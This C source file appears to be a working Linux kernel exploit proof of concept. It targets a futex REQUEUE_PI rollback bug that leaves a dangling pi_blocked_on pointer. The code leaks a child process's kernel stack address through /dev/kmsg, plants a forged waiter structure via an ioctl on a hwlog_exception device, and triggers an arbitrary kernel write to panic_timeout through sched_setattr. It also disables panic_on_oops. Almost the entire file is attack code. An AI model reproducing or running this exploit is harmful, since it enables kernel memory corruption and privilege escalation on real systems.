/* Stack-based A, done correctly.
 *
 * The walked task is the one whose ->pi_blocked_on dangles (the CVE leaves the
 * BLOCKED task's field pointing at a dead waiter on ITS stack).  So A must be
 * that task's stack + 0x3870.
 *
 * Design: use a FORKED CHILD as the blocked task, so its "main thread" is the
 * one that blocks -- and we can obtain that child's stack from the leak of an
 * earlier child, exploiting slab reuse (measured 3/7 exact hits, all within a
 * 240 KiB window).
 *
 *   1. fork C1 -> C1 faults -> read s1 = C1's task.stack; C1 dies
 *   2. fork C2 (its stack likely == s1)
 *   3. parent thread H owns `target`, then blocks on `inner`
 *   4. C2 locks `inner`, then waits on `park` with REQUEUE_PI into `target`
 *      -> deadlock between H (wants inner) and C2 (wants target)
 *   5. parent does CMP_REQUEUE_PI -> -EDEADLK rollback -> C2's pi_blocked_on
 *      dangles at C2_stack + 0x3bf0
 *   6. C2 does ioctl(0xad01) with the carrier at C2_stack + 0x3870
 *   7. parent calls sched_setattr(C2_pid) -> walk dereferences A
 *
 * Target for the store: panic_timeout, so success is visible via
 * /proc/sys/kernel/panic (self-reference write stores the address there).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_ready;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

static void *owner_thread(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);   /* H owns target */
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);    /* H wants inner (C2 has it) -> blocks */
    return NULL;
}

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long a, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &a, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = a; break; }
    }
    fclose(f);
    return found;
}

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); timeout_ms--; continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

static long read_panic(void)
{
    char b[64] = {0};
    int fd = open("/proc/sys/kernel/panic", O_RDONLY);
    if (fd < 0) return -1;
    read(fd, b, sizeof b - 1);
    close(fd);
    return strtol(b, NULL, 10);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    sfd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (sfd >= 0) { write(sfd, "1\n", 2); close(sfd); }

    unsigned long long init_task = ksym("init_task");
    unsigned long long pt = ksym("panic_timeout");
    printf("[v2] init_task=%#llx panic_timeout=%#llx\n", init_task, pt);
    printf("[v2] panic(before)=%ld\n", read_panic());
    fflush(stdout);

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    /* 1. leak a child's stack */
    pid_t c1 = fork();
    if (c1 == 0) { volatile int *p = (volatile int *)0x12345000; *p = 1; _exit(0); }
    uint64_t s1 = 0;
    for (int i = 0; i < 200 && !s1; i++) { s1 = read_stack_leak(100); if (!s1) usleep(20000); }
    int st; waitpid(c1, &st, 0);
    printf("[v2] leaked stack = %#llx\n", (unsigned long long)s1);
    if (!s1) return 1;
    fflush(stdout);

    /* 2. fork C2 -- the blocked task whose stack we assume is s1.
     * Hand it s1 through the shared mapping (not a pipe: the child must not
     * close the read end before the parent writes). */
    *(uint64_t *)((char *)pg + 64) = s1;
    __sync_synchronize();
    pid_t c2 = fork();
    if (c2 == 0) {
        uint64_t sv = *(uint64_t *)((char *)pg + 64);
        if (!sv) _exit(5);

        /* C2's main thread locks inner, then waits on park -> REQUEUE_PI target */
        *inner = 0;
        futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
        printf("[v2] C2 got inner, about to wait on park\n"); fflush(stdout);
        struct timespec ts;
        clock_gettime(CLOCK_REALTIME, &ts);
        ts.tv_sec += 2;
        futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
        printf("[v2] C2 wait returned errno=%d\n", errno); fflush(stdout);

        /* rollback done: C2's pi_blocked_on dangles.  Fill the carrier. */
        uint64_t A = sv + BUF_BASE_OFF;
        uint64_t x27 = pt - 0x18;
        memset(g_buf, 0, sizeof g_buf);
        *(uint64_t *)(g_buf + 0x10) = x27;
        *(uint64_t *)(g_buf + 0x18) = init_task;
        *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = A;
        *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;
        printf("[v2] C2 A=%#llx x27=%#llx\n", (unsigned long long)A, (unsigned long long)x27);
        fflush(stdout);

        FILE *f = fopen("/proc/misc", "r");
        int minor = -1;
        if (f) { char l[256]; while (fgets(l, sizeof l, f))
                 if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
        if (minor < 0) _exit(6);
        mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
        g_fd = open("/tmp/hwlog_exc", O_RDWR);
        if (g_fd < 0) _exit(7);
        ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
        printf("[v2] C2 carrier written, waiting to be walked\n"); fflush(stdout);
        for (;;) pause();
    }
    /* 3. owner thread: takes target, then blocks on inner (held by C2) */
    pthread_t h;
    pthread_create(&h, NULL, owner_thread, NULL);
    usleep(80000);

    printf("[v2] parent doing CMP_REQUEUE_PI to trigger rollback\n"); fflush(stdout);
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[v2] requeue=%ld errno=%d (%s)\n", r, errno, strerror(errno));
    fflush(stdout);
    usleep(150000);

    /* 4. walk: sched_setattr on C2 (its pi_blocked_on is dangling) */
    printf("[v2] sched_setattr on C2 (pid %d)\n", c2); fflush(stdout);
    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    long sr = syscall(__NR_sched_setattr, c2, &a, 0);
    printf("[v2] sched_setattr -> %ld errno=%d\n", sr, errno);
    fflush(stdout);
    usleep(200000);

    printf("[v2] panic(after)=%ld  expected low32=%#lx\n",
           read_panic(), (unsigned long)(pt & 0xffffffffu));
    kill(c2, SIGKILL);
    waitpid(c2, &st, 0);
    printf("[v2] done\n");
    return 0;
}
